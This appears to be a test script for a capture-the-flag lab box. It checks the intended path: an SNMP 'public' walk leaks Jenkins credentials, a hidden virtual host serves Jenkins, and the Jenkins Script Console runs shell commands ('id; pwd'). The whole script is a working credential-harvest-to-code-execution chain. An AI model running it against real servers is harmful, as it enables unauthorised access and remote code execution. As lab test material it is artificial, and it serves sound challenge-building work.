#!/bin/sh
# Exercise the intended remote path through SNMP and the hidden Jenkins vhost.
set -u

target=${1:-127.0.0.1}
snmp_port=${SNMP_PORT:-161}
web_port=${WEB_PORT:-8080}
http_port=${HTTP_PORT:-80}
ok=0
bad=0
cookie_jar=$(mktemp)
trap 'rm -f "$cookie_jar"' EXIT

pass() { ok=$((ok + 1)); echo "  ok    $1"; }
fail() { bad=$((bad + 1)); echo "  FAIL  $1"; }

landing=$(curl -fsS --max-time 3 "http://$target:$http_port/" 2>/dev/null || true)
case "$landing" in
    *"Apache2 Ubuntu Default Page"*) pass "port 80 serves the Ubuntu default page" ;;
    *) fail "port 80 landing page" ;;
esac

walk=$(snmpwalk -v2c -c public -t 2 -r 1 "udp:$target:$snmp_port" \
    .1.3.6.1.4.1.8072.1.3.2 2>/dev/null || true)
jenkins_host=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_HOST=//p' | tail -n 1)
jenkins_user=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_USER=//p' | tail -n 1)
jenkins_pass=$(printf '%s\n' "$walk" | sed -n 's/.*JENKINS_PASS=//p' | tail -n 1)
if [ -n "$jenkins_host" ] && [ -n "$jenkins_user" ] && [ -n "$jenkins_pass" ]; then
    pass "SNMP public walk exposes the Jenkins configuration"
else
    fail "SNMP Jenkins configuration"
fi

attempt=0
jenkins_code=502
while [ "$attempt" -lt 90 ]; do
    jenkins_code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 3 \
        -H "Host: $jenkins_host" "http://$target:$web_port/login" || true)
    [ "$jenkins_code" != 502 ] && [ "$jenkins_code" != 503 ] && [ "$jenkins_code" != 000 ] && break
    attempt=$((attempt + 1))
    sleep 1
done

default_code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 3 \
    -H 'Host: random.alphactf.local' "http://$target:$web_port/" || true)
jenkins_page=$(curl -sS --max-time 3 -H "Host: $jenkins_host" \
    "http://$target:$web_port/login" 2>/dev/null || true)
[ "$default_code" = 200 ] && [ "$jenkins_code" = 200 ] \
    && pass "the Jenkins vhost differs from the wildcard response" \
    || fail "vhost response codes: default=$default_code jenkins=$jenkins_code"
case "$jenkins_page" in
    *"Jenkins"*"Sign in"*) pass "the hidden vhost serves Jenkins" ;;
    *) fail "Jenkins login page" ;;
esac

bad_code=$(curl -sS -o /dev/null -w '%{http_code}' --max-time 3 -u "$jenkins_user:wrong" \
    -H "Host: $jenkins_host" "http://$target:$web_port/whoAmI/api/json" 2>/dev/null || true)
good_auth=$(curl -fsS --max-time 3 -u "$jenkins_user:$jenkins_pass" -H "Host: $jenkins_host" \
    "http://$target:$web_port/whoAmI/api/json" 2>/dev/null || true)
if [ "$bad_code" = 401 ] || [ "$bad_code" = 403 ]; then
    pass "invalid credentials are rejected"
else
    fail "invalid credentials returned $bad_code"
fi
if printf '%s' "$good_auth" | grep -Fq "\"name\":\"$jenkins_user\"" \
        && printf '%s' "$good_auth" | grep -Fq '"authenticated":true'; then
    pass "leaked credentials authenticate to Jenkins"
else
    fail "authenticated Jenkins identity"
fi

crumb_json=$(curl -fsS --max-time 3 -c "$cookie_jar" -u "$jenkins_user:$jenkins_pass" -H "Host: $jenkins_host" \
    "http://$target:$web_port/crumbIssuer/api/json" 2>/dev/null || true)
crumb_field=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumbRequestField":"\([^"]*\)".*/\1/p')
crumb=$(printf '%s' "$crumb_json" | sed -n 's/.*"crumb":"\([^"]*\)".*/\1/p')
script_output=$(curl -fsS --max-time 10 -u "$jenkins_user:$jenkins_pass" \
    -b "$cookie_jar" -H "Host: $jenkins_host" -H "$crumb_field: $crumb" \
    --data-urlencode 'script=println(["/bin/sh","-c","id; pwd"].execute().text)' \
    "http://$target:$web_port/scriptText" 2>/dev/null || true)
case "$script_output" in
    *"uid=1000(builder)"*"/home/builder"*) pass "Jenkins Script Console executes as builder" ;;
    *) fail "Jenkins Script Console output: $script_output" ;;
esac

echo
echo "== $ok passed, $bad failed"
exit "$bad"
